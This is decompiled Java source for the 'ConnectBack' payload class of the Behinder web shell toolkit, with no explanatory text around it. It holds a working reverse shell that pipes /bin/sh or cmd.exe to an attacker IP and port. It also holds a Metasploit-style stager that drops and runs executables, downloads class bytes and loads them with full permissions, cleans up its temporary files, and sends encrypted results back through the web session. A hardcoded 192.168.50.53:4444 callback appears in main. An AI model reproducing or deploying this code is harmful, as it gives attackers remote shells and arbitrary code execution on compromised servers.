/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.payload.java;

import java.io.BufferedReader;
import java.io.BufferedWriter;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataInputStream;
import java.io.File;
import java.io.FileNotFoundException;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.OutputStreamWriter;
import java.io.PrintStream;
import java.lang.reflect.Method;
import java.net.ServerSocket;
import java.net.Socket;
import java.net.URL;
import java.net.URLConnection;
import java.security.AllPermission;
import java.security.CodeSource;
import java.security.Permissions;
import java.security.ProtectionDomain;
import java.security.cert.Certificate;
import java.util.HashMap;
import java.util.Locale;
import java.util.Map;
import java.util.Properties;
import java.util.Random;
import java.util.Stack;
import java.util.StringTokenizer;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

public class ConnectBack
extends ClassLoader
implements Runnable {
    public static String type;
    public static String ip;
    public static String port;
    private Object Request;
    private Object Response;
    private Object Session;
    InputStream dn;
    OutputStream rm;
    private static final String OS_NAME;
    private static final String PATH_SEP;
    private static final boolean IS_AIX;
    private static final boolean IS_DOS;
    private static final String JAVA_HOME;

    public ConnectBack(InputStream dn, OutputStream rm) {
        this.dn = dn;
        this.rm = rm;
    }

    public ConnectBack() {
    }

    /*
     * WARNING - Removed try catching itself - possible behaviour change.
     * Loose catch block
     */
    public boolean equals(Object obj) {
        block13: {
            HashMap<String, String> result = new HashMap<String, String>();
            this.fillContext(obj);
            if (type.equals("shell")) {
                this.shellConnect();
            } else if (type.equals("meter")) {
                this.meterConnect();
            }
            result.put("status", "success");
            try {
                Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write = so.getClass().getMethod("write", byte[].class);
                write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
            } catch (Exception so) {}
            break block13;
            catch (Exception e) {
                try {
                    result.put("status", "fail");
                    result.put("msg", e.getMessage());
                } catch (Throwable throwable) {
                    try {
                        Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                        Method write = so.getClass().getMethod("write", byte[].class);
                        write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    } catch (Exception exception) {
                        // empty catch block
                    }
                    throw throwable;
                }
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                } catch (Exception exception) {}
            }
        }
        return true;
    }

    @Override
    public void run() {
        BufferedReader hz = null;
        BufferedWriter cns = null;
        try {
            int length;
            hz = new BufferedReader(new InputStreamReader(this.dn));
            cns = new BufferedWriter(new OutputStreamWriter(this.rm));
            char[] buffer = new char[8192];
            while ((length = hz.read(buffer, 0, buffer.length)) > 0) {
                cns.write(buffer, 0, length);
                cns.flush();
            }
        } catch (Exception exception) {
            // empty catch block
        }
        try {
            if (hz != null) {
                hz.close();
            }
            if (cns != null) {
                cns.close();
            }
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private void shellConnect() throws Exception {
        String ShellPath = System.getProperty("os.name").toLowerCase().indexOf("windows") == -1 ? new String("/bin/sh") : new String("cmd.exe");
        Socket socket = new Socket(ip, Integer.parseInt(port));
        Process process = Runtime.getRuntime().exec(ShellPath);
        new Thread(new ConnectBack(process.getInputStream(), socket.getOutputStream())).start();
        new Thread(new ConnectBack(socket.getInputStream(), process.getOutputStream())).start();
    }

    public static void main(String[] args2) {
        try {
            ConnectBack c = new ConnectBack();
            ip = "192.168.50.53";
            port = "4444";
            c.meterConnect();
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private void meterConnect() throws Exception {
        Properties props = new Properties();
        Class<ConnectBack> clazz = ConnectBack.class;
        String clazzFile = clazz.getName().replace('.', '/') + ".class";
        props.put("LHOST", ip);
        props.put("LPORT", port);
        String executableName = props.getProperty("Executable");
        if (executableName != null) {
            File dummyTempFile = File.createTempFile("~spawn", ".tmp");
            dummyTempFile.delete();
            File tempDir = new File(dummyTempFile.getAbsolutePath() + ".dir");
            tempDir.mkdir();
            File executableFile = new File(tempDir, executableName);
            ConnectBack.writeEmbeddedFile(clazz, executableName, executableFile);
            props.remove("Executable");
            props.put("DroppedExecutable", executableFile.getCanonicalPath());
        }
        int spawn = Integer.parseInt(props.getProperty("Spawn", "0"));
        String droppedExecutable = props.getProperty("DroppedExecutable");
        if (spawn > 0) {
            props.setProperty("Spawn", String.valueOf(spawn - 1));
            File dummyTempFile = File.createTempFile("~spawn", ".tmp");
            dummyTempFile.delete();
            File tempDir = new File(dummyTempFile.getAbsolutePath() + ".dir");
            File propFile = new File(tempDir, "metasploit.dat");
            File classFile = new File(tempDir, clazzFile);
            classFile.getParentFile().mkdirs();
            ConnectBack.writeEmbeddedFile(clazz, clazzFile, classFile);
            if (props.getProperty("URL", "").startsWith("https:")) {
                ConnectBack.writeEmbeddedFile(clazz, "metasploit/PayloadTrustManager.class", new File(classFile.getParentFile(), "PayloadTrustManager.class"));
            }
            if (props.getProperty("AESPassword", null) != null) {
                ConnectBack.writeEmbeddedFile(clazz, "metasploit/AESEncryption.class", new File(classFile.getParentFile(), "AESEncryption.class"));
            }
            FileOutputStream fos = new FileOutputStream(propFile);
            props.store(fos, "");
            fos.close();
            Process proc = Runtime.getRuntime().exec(new String[]{ConnectBack.getJreExecutable("java"), "-classpath", tempDir.getAbsolutePath(), clazz.getName()});
            proc.getInputStream().close();
            proc.getErrorStream().close();
            Thread.sleep(2000L);
            File[] files = new File[]{classFile, classFile.getParentFile(), propFile, tempDir};
            for (int i = 0; i < files.length; ++i) {
                for (int j = 0; j < 10 && !files[i].delete(); ++j) {
                    files[i].deleteOnExit();
                    Thread.sleep(100L);
                }
            }
        } else if (droppedExecutable != null) {
            File droppedFile = new File(droppedExecutable);
            if (!IS_DOS) {
                try {
                    try {
                        File.class.getMethod("setExecutable", Boolean.TYPE).invoke(droppedFile, Boolean.TRUE);
                    } catch (NoSuchMethodException ex) {
                        Runtime.getRuntime().exec(new String[]{"chmod", "+x", droppedExecutable}).waitFor();
                    }
                } catch (Exception ex) {
                    // empty catch block
                }
            }
            Runtime.getRuntime().exec(new String[]{droppedExecutable});
            if (!IS_DOS) {
                droppedFile.delete();
                droppedFile.getParentFile().delete();
            }
        } else {
            OutputStream out;
            InputStream in;
            int lPort = Integer.parseInt(props.getProperty("LPORT", "4444"));
            String lHost = props.getProperty("LHOST", null);
            String url = props.getProperty("URL", null);
            if (lPort <= 0) {
                in = System.in;
                out = System.out;
            } else if (url != null) {
                if (url.startsWith("raw:")) {
                    in = new ByteArrayInputStream(url.substring(4).getBytes("ISO-8859-1"));
                } else if (url.startsWith("https:")) {
                    URLConnection uc = new URL(url).openConnection();
                    Class.forName("metasploit.PayloadTrustManager").getMethod("useFor", URLConnection.class).invoke(null, uc);
                    in = uc.getInputStream();
                } else {
                    in = new URL(url).openStream();
                }
                out = new ByteArrayOutputStream();
            } else {
                Socket socket;
                if (lHost != null) {
                    socket = new Socket(lHost, lPort);
                } else {
                    ServerSocket serverSocket = new ServerSocket(lPort);
                    socket = serverSocket.accept();
                    serverSocket.close();
                }
                in = socket.getInputStream();
                out = socket.getOutputStream();
            }
            String aesPassword = props.getProperty("AESPassword", null);
            if (aesPassword != null) {
                Object[] streams = (Object[])Class.forName("metasploit.AESEncryption").getMethod("wrapStreams", InputStream.class, OutputStream.class, String.class).invoke(null, in, out, aesPassword);
                in = (InputStream)streams[0];
                out = (OutputStream)streams[1];
            }
            StringTokenizer stageParamTokenizer = new StringTokenizer("Payload -- " + props.getProperty("StageParameters", ""), " ");
            String[] stageParams = new String[stageParamTokenizer.countTokens()];
            for (int i = 0; i < stageParams.length; ++i) {
                stageParams[i] = stageParamTokenizer.nextToken();
            }
            new ConnectBack().bootstrap(in, out, props.getProperty("EmbeddedStage", null), stageParams);
        }
    }

    private static void writeEmbeddedFile(Class clazz, String resourceName, File targetFile) throws FileNotFoundException, IOException {
        int len;
        InputStream in = clazz.getResourceAsStream("/" + resourceName);
        FileOutputStream fos = new FileOutputStream(targetFile);
        byte[] buf = new byte[4096];
        while ((len = in.read(buf)) != -1) {
            fos.write(buf, 0, len);
        }
        fos.close();
    }

    private final void bootstrap(InputStream rawIn, OutputStream out, String embeddedStageName, String[] stageParameters) throws Exception {
        try {
            Class<?> clazz;
            DataInputStream in = new DataInputStream(rawIn);
            Permissions permissions = new Permissions();
            permissions.add(new AllPermission());
            ProtectionDomain pd = new ProtectionDomain(new CodeSource(new URL("file:///"), new Certificate[0]), permissions);
            if (embeddedStageName == null) {
                int length = in.readInt();
                do {
                    byte[] classfile = new byte[length];
                    in.readFully(classfile);
                    clazz = this.defineClass(null, classfile, 0, length, pd);
                    this.resolveClass(clazz);
                } while ((length = in.readInt()) > 0);
            } else {
                clazz = Class.forName("javapayload.stage." + embeddedStageName);
            }
            Object stage = clazz.newInstance();
            clazz.getMethod("start", DataInputStream.class, OutputStream.class, String[].class).invoke(stage, in, out, stageParameters);
        } catch (Throwable t2) {
            t2.printStackTrace(new PrintStream(out));
        }
    }

    private static String getJreExecutable(String command) {
        File jExecutable = null;
        if (IS_AIX) {
            jExecutable = ConnectBack.findInDir(JAVA_HOME + "/sh", command);
        }
        if (jExecutable == null) {
            jExecutable = ConnectBack.findInDir(JAVA_HOME + "/bin", command);
        }
        if (jExecutable != null) {
            return jExecutable.getAbsolutePath();
        }
        return ConnectBack.addExtension(command);
    }

    private static String addExtension(String command) {
        return command + (IS_DOS ? ".exe" : "");
    }

    private static File findInDir(String dirName, String commandName) {
        File dir = ConnectBack.normalize(dirName);
        File executable = null;
        if (dir.exists() && !(executable = new File(dir, ConnectBack.addExtension(commandName))).exists()) {
            executable = null;
        }
        return executable;
    }

    private static File normalize(String path) {
        Stack<String> s = new Stack<String>();
        String[] dissect = ConnectBack.dissect(path);
        s.push(dissect[0]);
        StringTokenizer tok = new StringTokenizer(dissect[1], File.separator);
        while (tok.hasMoreTokens()) {
            String thisToken = tok.nextToken();
            if (".".equals(thisToken)) continue;
            if ("..".equals(thisToken)) {
                if (s.size() < 2) {
                    return new File(path);
                }
                s.pop();
                continue;
            }
            s.push(thisToken);
        }
        StringBuffer sb = new StringBuffer();
        for (int i = 0; i < s.size(); ++i) {
            if (i > 1) {
                sb.append(File.separatorChar);
            }
            sb.append(s.elementAt(i));
        }
        return new File(sb.toString());
    }

    private static String[] dissect(String path) {
        char sep = File.separatorChar;
        path = path.replace('/', sep).replace('\\', sep);
        String root = null;
        int colon = path.indexOf(58);
        if (colon > 0 && IS_DOS) {
            int next = colon + 1;
            root = path.substring(0, next);
            char[] ca = path.toCharArray();
            root = root + sep;
            next = ca[next] == sep ? next + 1 : next;
            StringBuffer sbPath = new StringBuffer();
            for (int i = next; i < ca.length; ++i) {
                if (ca[i] == sep && ca[i - 1] == sep) continue;
                sbPath.append(ca[i]);
            }
            path = sbPath.toString();
        } else if (path.length() > 1 && path.charAt(1) == sep) {
            int nextsep = path.indexOf(sep, 2);
            root = (nextsep = path.indexOf(sep, nextsep + 1)) > 2 ? path.substring(0, nextsep + 1) : path;
            path = path.substring(root.length());
        } else {
            root = File.separator;
            path = path.substring(1);
        }
        return new String[]{root, path};
    }

    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version2 = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                Object Encoder2;
                Class<?> Base642;
                if (version2.compareTo("1.9") >= 0) {
                    this.getClass();
                    Base642 = Class.forName("java.util.Base64");
                    Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
                    value = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                } else {
                    this.getClass();
                    Base642 = Class.forName("sun.misc.BASE64Encoder");
                    Encoder2 = Base642.newInstance();
                    value = (String)Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                    value = value.replace("\n", "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, "AES");
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        return this.base64encode(bos.toByteArray()).getBytes();
    }

    private String base64encode(byte[] data) throws Exception {
        String result = "";
        String version2 = System.getProperty("java.version");
        try {
            this.getClass();
            Class<?> Base642 = Class.forName("java.util.Base64");
            Object Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
            result = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{data});
        } catch (Throwable error) {
            this.getClass();
            Class<?> Base643 = Class.forName("sun.misc.BASE64Encoder");
            Object Encoder3 = Base643.newInstance();
            result = (String)Encoder3.getClass().getMethod("encode", byte[].class).invoke(Encoder3, new Object[]{data});
            result = result.replace("\n", "").replace("\r", "");
        }
        return result;
    }

    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map objMap = (Map)obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; ++i) {
            buf[i] = (byte)random.nextInt(256);
        }
        return buf;
    }

    static {
        OS_NAME = System.getProperty("os.name").toLowerCase(Locale.ENGLISH);
        PATH_SEP = System.getProperty("path.separator");
        IS_AIX = "aix".equals(OS_NAME);
        IS_DOS = PATH_SEP.equals(";");
        JAVA_HOME = System.getProperty("java.home");
    }
}

